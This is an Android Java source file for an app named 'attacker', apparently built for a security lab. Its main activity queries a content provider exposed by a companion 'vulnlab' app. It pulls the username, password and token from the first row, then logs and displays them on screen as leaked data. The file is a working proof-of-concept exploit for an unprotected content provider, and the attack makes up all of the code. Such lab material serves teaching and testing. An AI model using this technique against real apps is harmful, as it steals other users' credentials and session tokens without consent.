package com.seulab.attacker;

import androidx.appcompat.app.AppCompatActivity;

import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
import android.widget.TextView;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "ATTACKER";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        TextView tv = new TextView(this);
        tv.setPadding(32, 32, 32, 32);
        setContentView(tv);

        Log.d(TAG, "App atacante iniciado");

        try {
            Uri uri = Uri.parse("content://com.seulab.vulnlab.provider/users");
            Log.d(TAG, "Consultando URI: " + uri);

            Cursor cursor = getContentResolver().query(
                    uri,
                    null,
                    null,
                    null,
                    null
            );

            if (cursor != null) {
                Log.d(TAG, "Cursor retornado. Total rows: " + cursor.getCount());

                if (cursor.moveToFirst()) {

                    int userIndex = cursor.getColumnIndex("username");
                    int passIndex = cursor.getColumnIndex("password");
                    int tokenIndex = cursor.getColumnIndex("token");

                    String user = cursor.getString(userIndex);
                    String pass = cursor.getString(passIndex);
                    String token = cursor.getString(tokenIndex);

                    Log.w(TAG, "DADOS VAZADOS -> user=" + user +
                            " pass=" + pass + " token=" + token);

                    tv.setText(
                            "🚨 DADOS VAZADOS 🚨\n\n" +
                                    "User: " + user + "\n" +
                                    "Pass: " + pass + "\n" +
                                    "Token: " + token
                    );

                } else {
                    Log.d(TAG, "Cursor vazio");
                    tv.setText("Nenhum dado encontrado");
                }

                cursor.close();
            } else {
                Log.e(TAG, "Cursor retornou NULL");
                tv.setText("Provider inacessível ou bloqueado");
            }

        } catch (SecurityException se) {
            Log.e(TAG, "SecurityException: provider protegido", se);
            tv.setText("Acesso negado (SecurityException)");

        } catch (Exception e) {
            Log.e(TAG, "Erro inesperado", e);
            tv.setText("Erro: " + e.getMessage());
        }
    }
}
